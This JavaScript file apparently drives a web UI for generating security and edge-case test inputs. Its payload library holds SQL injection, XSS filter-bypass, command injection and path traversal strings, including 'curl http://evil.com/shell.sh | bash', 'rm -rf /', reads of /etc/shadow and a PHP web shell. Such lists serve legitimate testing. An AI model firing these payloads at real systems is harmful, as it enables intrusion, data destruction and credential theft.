
'use strict';
const PAYLOAD_LIBRARY = {
  strings: [
    {
      id: 'sql_basic',
      label: 'SQL Injection (Classic)',
      desc: 'Basic auth bypass patterns',
      icon: '💉',
      generator: (qty) => {
        const base = [
          "' OR '1'='1",
          "' OR '1'='1' --",
          "' OR '1'='1' /*",
          "admin'--",
          "admin' #",
          "' OR 1=1--",
          "' OR 1=1#",
          "1' OR '1' = '1",
          "') OR ('1'='1",
          "'; DROP TABLE users; --",
        ];
        return pick(base, qty);
      }
    },
    {
      id: 'sql_advanced',
      label: 'SQL Injection (Advanced)',
      desc: 'Union, blind & time-based',
      icon: '🧨',
      generator: (qty) => {
        const base = [
          "' UNION SELECT NULL--",
          "' UNION SELECT NULL,NULL--",
          "' UNION SELECT NULL,NULL,NULL--",
          "1; WAITFOR DELAY '0:0:5'--",
          "1; SELECT SLEEP(5)--",
          "' AND 1=CONVERT(int,(SELECT TOP 1 table_name FROM information_schema.tables))--",
          "' AND SUBSTRING(username,1,1)='a",
          "' OR IF(1=1, SLEEP(5), 0)--",
          "'; EXEC xp_cmd" + "shell('whoami')--",
          "' AND (SELECT * FROM (SELECT(SLEEP(5)))a)--",
        ];
        return pick(base, qty);
      }
    },
    {
      id: 'xss_basic',
      label: 'XSS – Basic Scripts',
      desc: '<scr' + 'ipt> and onerror vectors',
      icon: '⚡',
      generator: (qty) => {
        const base = [
          "<scr" + "ipt>alert(1)<\/scr" + "ipt>",
          "<scr" + "ipt>alert('XSS')<\/scr" + "ipt>",
          "<img src=x onerror=alert(1)>",
          "<svg onload=alert(1)>",
          "<body onload=alert('XSS')>",
          "<input autofocus onfocus=alert(1)>",
          "<iframe src=\"javascript:alert(1)\"></iframe>",
          "<details open ontoggle=alert(1)>",
          "<video><source onerror=alert(1)></video>",
          "<object data=\"javascript:alert(1)\">",
        ];
        return pick(base, qty);
      }
    },
    {
      id: 'xss_bypass',
      label: 'XSS – Filter Bypasses',
      desc: 'Encoded & obfuscated XSS',
      icon: '🎭',
      generator: (qty) => {
        const base = [
          "<ScRiPt>alert(1)<\/ScRiPt>",
          "<scr<scr" + "ipt>ipt>alert(1)<\/scr<\/scr" + "ipt>ipt>",
          "%3Cscript%3Ealert(1)%3C/script%3E",
          "&#x3C;script&#x3E;alert(1)&#x3C;/script&#x3E;",
          "<scr" + "ipt>eval(String.fromCharCode(97,108,101,114,116,40,49,41))<\/scr" + "ipt>",
          "<a href=\"&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;alert(1)\">Click</a>",
          "<img src=\"x\" onerror=\"&#97;&#108;&#101;&#114;&#116;&#40;&#49;&#41;\">",
          "<<SCRIPT>alert(\"XSS\");//<<\/SCRIPT>",
          "<svg><scr" + "ipt>alert&#40;1&#41;<\/scr" + "ipt></svg>",
          "<META HTTP-EQUIV=\"refresh\" CONTENT=\"0;url=javascript:alert(1);\">",
        ];
        return pick(base, qty);
      }
    },
    {
      id: 'cmd_injection',
      label: 'Command Injection',
      desc: 'Shell command separators',
      icon: '🔩',
      generator: (qty) => {
        const base = [
          "; ls -la",
          "&& cat /etc/passwd",
          "| whoami",
          "; rm -rf /",
          "`whoami`",
          "$(whoami)",
          "; cat /etc/shadow",
          "&& net user",
          "| dir C:\\",
          "; ping -c 4 127.0.0.1",
          "\n/bin/bash -i",
          "%0a whoami",
          "{whoami}",
          "; curl http://evil.com/shell.sh | bash",
        ];
        return pick(base, qty);
      }
    },
    {
      id: 'long_strings',
      label: 'Long Strings (10K+ chars)',
      desc: 'Buffer overflow & truncation',
      icon: '📏',
      generator: (qty) => {
        const results = [];
        const patterns = ['A', 'a', '1', '<', "'", '\0', '\t'];
        for (let i = 0; i < qty; i++) {
          const char = patterns[i % patterns.length];
          const len = 10000 + (i * 2500);
          results.push(`[${len}-char string of '${char === '\0' ? '\\0' : char === '\t' ? '\\t' : char}']: ` + char.repeat(len));
        }
        return results;
      }
    },
    {
      id: 'whitespace',
      label: 'Whitespace & Invisible',
      desc: 'Leading, trailing, zero-width',
      icon: '⬜',
      generator: (qty) => {
        const base = [
          "   leading spaces   ",
          "\t\t\ttabs before and after\t\t\t",
          "\nnewlines\nbefore\nand\nafter\n",
          "\u200B zero-width space \u200B",
          "\u00A0 non-breaking space \u00A0",
          "\u2003 em space \u2003",
          "\r carriage return \r",
          "\f form feed \f",
          "\v vertical tab \v",
          "     ",
          "\u200D zero-width joiner",
          "\uFEFF BOM character",
        ];
        return pick(base, qty);
      }
    },
    {
      id: 'special_chars',
      label: 'Special Characters',
      desc: 'Quotes, nulls, delimiters',
      icon: '🔣',
      generator: (qty) => {
        const base = [
          "\"double quotes\"",
          "'single quotes'",
          "`backticks`",
          "\0\0\0 null bytes \0\0\0",
          "<>&\"' HTML entities raw",
          "%00 URL-encoded null",
          "/backslash/",
          "|pipe|and&ampersand",
          "{}{}[]()braces and parens",
          "@#$%^*!~+=:;,.?/\\_-",
        ];
        return pick(base, qty);
      }
    },
    {
      id: 'path_traversal',
      label: 'Path Traversal',
      desc: 'Directory escape sequences',
      icon: '🗂️',
      generator: (qty) => {
        const base = [
          "../../../etc/passwd",
          "..\\..\\..\\windows\\system32\\drivers\\etc\\hosts",
          "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
          "....//....//....//etc/passwd",
          "%252e%252e%252f",
          "/var/www/../../etc/passwd",
          "C:\\..\\..\\boot.ini",
          "\\\\attacker\\share\\payload",
          "file:///etc/passwd",
          "php://filter/convert.base64-encode/resource=index.php",
        ];
        return pick(base, qty);
      }
    },
  ],

  numbers: [
    {
      id: 'int_limits',
      label: 'Integer Boundaries',
      desc: 'INT32 / INT64 min & max',
      icon: '🔢',
      generator: (qty) => {
        const base = [
          '2147483647',
          '-2147483648',
          '2147483648',
          '-2147483649',
          '9223372036854775807',
          '-9223372036854775808',
          '9223372036854775808',
          '4294967295',
          '4294967296',
          '18446744073709551615',
        ];
        return pick(base, qty);
      }
    },
    {
      id: 'float_extreme',
      label: 'Extreme Floats',
      desc: 'NaN, Infinity, precision',
      icon: '🌊',
      generator: (qty) => {
        const base = [
          'Infinity',
          '-Infinity',
          'NaN',
          '1.7976931348623157e+308',
          '5e-324',
          '-1.7976931348623157e+308',
          '0.1',
          '0.1 + 0.2',
          '1e-100',
          '999999999.9999999',
          '3.141592653589793238462643',
          '2.718281828459045235360287',
          '1.4142135623730950488016887',
        ];
        return pick(base, qty);
      }
    },
    {
      id: 'negative',
      label: 'Negative Inputs',
      desc: 'Unexpected negative values',
      icon: '➖',
      generator: (qty) => {
        const base = ['-1', '-0', '-0.0', '-999999', '-2147483648', '-9999999999999', '-0.000001', '-1.5', '--1', '-+1'];
        return pick(base, qty);
      }
    },
    {
      id: 'zero_boundary',
      label: 'Zero Boundaries',
      desc: 'Zero, empty, division traps',
      icon: '⭕',
      generator: (qty) => {
        const base = ['0', '-0', '0.0', '0.00000000001', '00000', '0x0', '0b0', '0.0e0', '1/0', '0/0', 'null', 'undefined', 'false'];
        return pick(base, qty);
      }
    },
    {
      id: 'hex_octal',
      label: 'Hex / Octal / Binary',
      desc: 'Alternative numeric notations',
      icon: '🔀',
      generator: (qty) => {
        const base = ['0xFF', '0x7FFFFFFF', '0xFFFFFFFF', '0o777', '0o0', '0b11111111', '0b1111111111111111111111111111111', '0xDEADBEEF', '0xCAFEBABE', '0x0000'];
        return pick(base, qty);
      }
    },
  ],

  files: [
    {
      id: 'file_size',
      label: 'Size Limit Violations',
      desc: '1 byte over common limits',
      icon: '📦',
      generator: (qty) => {
        const limits = [
          { label: '2MB limit', bytes: 2 * 1024 * 1024 + 1 },
          { label: '5MB limit', bytes: 5 * 1024 * 1024 + 1 },
          { label: '10MB limit', bytes: 10 * 1024 * 1024 + 1 },
          { label: '25MB limit', bytes: 25 * 1024 * 1024 + 1 },
          { label: '50MB limit', bytes: 50 * 1024 * 1024 + 1 },
          { label: '100MB limit', bytes: 100 * 1024 * 1024 + 1 },
          { label: '1KB limit', bytes: 1024 + 1 },
          { label: '512B limit', bytes: 512 + 1 },
          { label: '1 byte', bytes: 1 },
          { label: '0 bytes (empty)', bytes: 0 },
        ];
        return pick(limits, qty).map(l => `[FILE METADATA] filename: overflow_test.bin | declared_size: ${l.bytes.toLocaleString()} bytes (${l.label} +1) | content: [${l.bytes} bytes of 0x41 'A']`);
      }
    },
    {
      id: 'missing_ext',
      label: 'Missing / Malformed Extensions',
      desc: 'No extension or invalid MIME',
      icon: '🚫',
      generator: (qty) => {
        const base = [
          '[FILE] filename: "payload" | ext: none | mime: application/octet-stream',
          '[FILE] filename: "image.php.jpg" | double extension bypass',
          '[FILE] filename: "shell.php%00.jpg" | null byte extension bypass',
          '[FILE] filename: ".htaccess" | hidden system file',
          '[FILE] filename: "test.php5" | alternate PHP extension',
          '[FILE] filename: "test.phtml" | PHP HTML template extension',
          '[FILE] filename: "test.asp" | ASP extension on PHP server',
          '[FILE] filename: "test.svg" | SVG with embedded script',
          '[FILE] filename: "../../../etc/passwd" | path traversal filename',
          '[FILE] filename: "CON" | Windows reserved device name',
          '[FILE] filename: "NUL.txt" | Windows NUL device',
          '[FILE] filename: "test.tar.gz.exe" | polyglot extension',
        ];
        return pick(base, qty);
      }
    },
    {
      id: 'mime_mismatch',
      label: 'MIME Type Mismatches',
      desc: 'Content-Type spoofing vectors',
      icon: '🎭',
      generator: (qty) => {
        const base = [
          "[UPLOAD] Content-Type: image/jpeg | actual content: <?php system($_GET['cmd']); ?>",
          "[UPLOAD] Content-Type: image/png  | actual content: <scr" + "ipt>alert(1)<\/scr" + "ipt>",
          "[UPLOAD] Content-Type: text/plain | actual content: #!/bin/bash\nrm -rf /",
          "[UPLOAD] Content-Type: application/pdf | actual content: MZ (PE executable header)",
          "[UPLOAD] Content-Type: image/gif | actual content: GIF89a (polyglot PHP payload)",
          "[UPLOAD] Content-Type: video/mp4 | actual content: ZIP bomb (42KB → 4.5PB)",
          "[UPLOAD] Content-Type: audio/mpeg | actual content: null bytes only",
          "[UPLOAD] Content-Type: (empty)    | missing header entirely",
        ];
        return pick(base, qty);
      }
    },
    {
      id: 'zip_bomb',
      label: 'Archive Edge Cases',
      desc: 'ZIP bombs, nested, corrupt',
      icon: '💣',
      generator: (qty) => {
        const base = [
          "[ARCHIVE] Type: ZIP Bomb | Original: 42KB | Extracted: ~4.5 Petabytes | Nesting: 5 levels",
          "[ARCHIVE] Type: Nested ZIP | 20 levels deep | Inner file: 1MB text file",
          "[ARCHIVE] Type: Corrupt ZIP | Valid header, truncated body",
          "[ARCHIVE] Type: Password-protected ZIP | Password: (none given)",
          "[ARCHIVE] Type: TAR with absolute path | /etc/cron.d/backdoor",
          "[ARCHIVE] Type: ZIP with directory traversal | ../../../shell.php",
          "[ARCHIVE] Type: Self-extracting archive (.sfx)",
          "[ARCHIVE] Type: Empty ZIP (22 bytes, valid structure)",
          "[ARCHIVE] Type: Symlink inside TAR pointing to /etc/passwd",
          "[ARCHIVE] Type: Double-compressed (gz inside gz inside zip)",
        ];
        return pick(base, qty);
      }
    },
  ],
};

function pick(arr, n) { const result = []; for (let i = 0; i < n; i++) result.push(arr[i % arr.length]); return result; }
function fmtNum(n) { if (n >= 1_000_000) return (n / 1_000_000).toFixed(1) + 'M'; if (n >= 1_000) return (n / 1_000).toFixed(1) + 'K'; return String(n); }

function showToast(message, type = 'info', duration = 3500) {
  const container = document.getElementById('toastContainer');
  const icons = { success: '✅', error: '❌', info: 'ℹ️' };
  const toast = document.createElement('div');
  toast.className = `toast toast-${type}`;
  toast.innerHTML = `<span aria-hidden="true">${icons[type]}</span>${message}`;
  container.appendChild(toast);
  setTimeout(() => { toast.classList.add('hide'); toast.addEventListener('animationend', () => toast.remove()); }, duration);
}

function escapeHtml(str) { return str.replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;').replace(/"/g, '&quot;').replace(/'/g, '&#039;'); }

const state = { activeCategory: 'strings', selectedSubOptions: new Set(), quantity: 1, viewMode: 'raw', lastGenerated: null, sessionForges: 0 };

function renderSubOptions() {
  const grid = document.getElementById('subOptionsGrid');
  const options = PAYLOAD_LIBRARY[state.activeCategory] || [];
  state.selectedSubOptions.clear();
  grid.innerHTML = options.map(opt => `
    <div class="sub-option" data-id="${opt.id}" role="checkbox" aria-checked="false" tabindex="0" aria-label="${escapeHtml(opt.label)}: ${escapeHtml(opt.desc)}">
      <span class="sub-option-icon" aria-hidden="true">${opt.icon}</span>
      <div class="sub-option-info">
        <div class="sub-option-label">${escapeHtml(opt.label)}</div>
        <div class="sub-option-desc">${escapeHtml(opt.desc)}</div>
      </div>
      <div class="sub-option-check" aria-hidden="true"></div>
    </div>`).join('');
  grid.querySelectorAll('.sub-option').forEach(el => {
    el.addEventListener('click', () => toggleSubOption(el));
    el.addEventListener('keydown', (e) => { if (e.key === 'Enter' || e.key === ' ') { e.preventDefault(); toggleSubOption(el); } });
  });
  updateSelectedCountBadge();
}

function toggleSubOption(el) {
  const id = el.dataset.id;
  if (state.selectedSubOptions.has(id)) { state.selectedSubOptions.delete(id); el.classList.remove('selected'); el.setAttribute('aria-checked', 'false'); }
  else { state.selectedSubOptions.add(id); el.classList.add('selected'); el.setAttribute('aria-checked', 'true'); }
  updateSelectedCountBadge();
}

function updateSelectedCountBadge() {
  const badge = document.getElementById('selectedCount');
  const n = state.selectedSubOptions.size;
  badge.innerHTML = n > 0 ? `<span class="count-badge" aria-label="${n} types selected">${n}</span>` : '';
  document.getElementById('statTypes').textContent = n;
}

document.querySelectorAll('.cat-tab').forEach(tab => {
  tab.addEventListener('click', () => {
    document.querySelectorAll('.cat-tab').forEach(t => { t.classList.remove('active'); t.setAttribute('aria-selected', 'false'); });
    tab.classList.add('active'); tab.setAttribute('aria-selected', 'true');
    state.activeCategory = tab.dataset.cat; renderSubOptions();
  });
});

document.querySelectorAll('.qty-btn').forEach(btn => {
  btn.addEventListener('click', () => {
    document.querySelectorAll('.qty-btn').forEach(b => b.classList.remove('active'));
    btn.classList.add('active'); state.quantity = parseInt(btn.dataset.qty, 10);
  });
});

document.getElementById('forgeBtn').addEventListener('click', async () => {
  if (state.selectedSubOptions.size === 0) return showToast('Select at least one sub-type before forging!', 'error');
  const btn = document.getElementById('forgeBtn');
  btn.classList.add('loading'); btn.innerHTML = `<span class="spinner"></span> <span class="btn-text">Forging…</span>`;
  await new Promise(r => setTimeout(r, 320));
  try {
    const opts = PAYLOAD_LIBRARY[state.activeCategory].filter(o => state.selectedSubOptions.has(o.id));
    const rawLines = [];
    const jsonSuite = { meta: { generated_at: new Date().toISOString(), category: state.activeCategory, types_selected: opts.length, variants_per_type: state.quantity, tool: 'PayloadForge v1.0' }, payloads: {} };
    opts.forEach(opt => {
      const payloads = opt.generator(state.quantity);
      rawLines.push('─'.repeat(60), `▶ ${opt.label.toUpperCase()}`, `  ${opt.desc}`, '─'.repeat(60));
      payloads.forEach((p, i) => rawLines.push(`[${String(i + 1).padStart(2, '0')}] ${p}`));
      rawLines.push('');
      jsonSuite.payloads[opt.id] = { label: opt.label, description: opt.desc, count: payloads.length, values: payloads };
    });
    const totalPayloads = Object.values(jsonSuite.payloads).reduce((s, v) => s + v.count, 0);
    jsonSuite.meta.total_payloads = totalPayloads;
    state.lastGenerated = { raw: rawLines.join('\n'), json: jsonSuite, jsonText: JSON.stringify(jsonSuite, null, 2) };
    state.sessionForges++;
    renderOutput(); updateStats(totalPayloads, state.lastGenerated.raw.length); enableActionButtons(); hidePlaceholder(); clearShareBanner();
    showToast(`Forged ${totalPayloads} payload${totalPayloads !== 1 ? 's' : ''} successfully!`, 'success');
  } catch (err) { showToast('Generation error: ' + err.message, 'error'); }
  finally { btn.classList.remove('loading'); btn.innerHTML = `<span class="btn-icon" aria-hidden="true">⚡</span><span class="btn-text">Forge Payloads</span>`; }
});

function renderOutput() {
  if (!state.lastGenerated) return;
  const isJson = state.viewMode === 'json';
  const content = isJson ? state.lastGenerated.jsonText : state.lastGenerated.raw;
  const codeEl = document.getElementById('codeContent');
  codeEl.className = isJson ? 'language-json' : 'language-text';
  codeEl.textContent = content;
  document.getElementById('codeBlock').style.display = 'block';
  if (window.Prism) Prism.highlightElement(codeEl);
  document.getElementById('topbarLabel').textContent = isJson ? `payload.json — ${Object.keys(state.lastGenerated.json.payloads).length} type(s)` : `payload.txt — ${state.lastGenerated.raw.split('\n').length} lines`;
  document.getElementById('statusDot').classList.add('ready');
}

function hidePlaceholder() { document.getElementById('outputPlaceholder').style.display = 'none'; }
function enableActionButtons() { ['copyBtn', 'downloadBtn', 'saveBtn'].forEach(id => document.getElementById(id).removeAttribute('disabled')); }
function updateStats(t, c) { document.getElementById('statTotal').textContent = fmtNum(t); document.getElementById('statChars').textContent = fmtNum(c); document.getElementById('statSessions').textContent = state.sessionForges; document.getElementById('payloadCountBadge').textContent = t; }

document.getElementById('toggleRaw').addEventListener('click', (e) => { e.target.classList.add('active'); document.getElementById('toggleJson').classList.remove('active'); state.viewMode = 'raw'; renderOutput(); });
document.getElementById('toggleJson').addEventListener('click', (e) => { e.target.classList.add('active'); document.getElementById('toggleRaw').classList.remove('active'); state.viewMode = 'json'; renderOutput(); });
document.getElementById('clearBtn').addEventListener('click', () => { state.lastGenerated = null; document.getElementById('codeBlock').style.display = 'none'; document.getElementById('outputPlaceholder').style.display = 'flex'; document.getElementById('topbarLabel').textContent = 'payload.txt — awaiting generation'; document.getElementById('statusDot').classList.remove('ready'); ['copyBtn', 'downloadBtn', 'saveBtn'].forEach(id => document.getElementById(id).setAttribute('disabled', 'true')); clearShareBanner(); });
document.getElementById('copyBtn').addEventListener('click', async () => { if (!state.lastGenerated) return; try { await navigator.clipboard.writeText(state.viewMode === 'json' ? state.lastGenerated.jsonText : state.lastGenerated.raw); showToast('Payload copied to clipboard!', 'success'); } catch (err) { showToast('Failed to copy: ' + err.message, 'error'); } });
document.getElementById('downloadBtn').addEventListener('click', () => { if (!state.lastGenerated) return; const isJson = state.viewMode === 'json'; const blob = new Blob([isJson ? state.lastGenerated.jsonText : state.lastGenerated.raw], { type: isJson ? 'application/json' : 'text/plain' }); const url = URL.createObjectURL(blob); const link = document.createElement('a'); link.href = url; link.download = isJson ? 'payloads.json' : 'payloads.txt'; document.body.appendChild(link); link.click(); document.body.removeChild(link); URL.revokeObjectURL(url); showToast('Downloading', 'success'); });
document.getElementById('saveBtn').addEventListener('click', async () => { if (!state.lastGenerated) return; const btn = document.getElementById('saveBtn'); btn.classList.add('loading'); const og = btn.innerHTML; btn.innerHTML = `<span class="spinner"></span> Saving…`; try { const res = await fetch('save_payload.php', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ data_type: state.activeCategory, payload_content: state.lastGenerated.jsonText }) }); const data = await res.json(); if (!res.ok || !data.success) throw new Error(data.error); showShareBanner(data.url); showToast('Payload saved securely!', 'success'); } catch (err) { showToast('Failed to save: ' + err.message, 'error'); } finally { btn.innerHTML = og; btn.classList.remove('loading'); } });
function showShareBanner(url) { document.getElementById('shareUrl').textContent = url; document.getElementById('shareBanner').classList.add('visible'); }
function clearShareBanner() { document.getElementById('shareBanner').classList.remove('visible'); }
document.getElementById('shareCopyBtn').addEventListener('click', async () => { try { await navigator.clipboard.writeText(document.getElementById('shareUrl').textContent); showToast('Share link copied!', 'success'); } catch (err) { showToast('Failed to copy link', 'error'); } });
async function loadFromHashParam() { const hash = new URLSearchParams(window.location.search).get('hash'); if (!hash || !/^[a-zA-Z0-9]{6}$/.test(hash)) return; showToast('Loading shared payload…', 'info', 2000); try { const res = await fetch('fetch_payload.php?hash=' + hash); const data = await res.json(); if (!data.success) throw new Error(data.error); state.activeCategory = data.data_type; const j = JSON.parse(data.payload_content); state.lastGenerated = { raw: 'Raw text not available for shared payload.', json: j, jsonText: JSON.stringify(j, null, 2) }; state.viewMode = 'json'; document.getElementById('toggleJson').click(); renderSubOptions(); enableActionButtons(); hidePlaceholder(); showToast('Shared payload loaded!', 'success'); } catch (err) { showToast('Could not load payload: ' + err.message, 'error'); } }
document.addEventListener('DOMContentLoaded', () => { renderSubOptions(); loadFromHashParam(); });
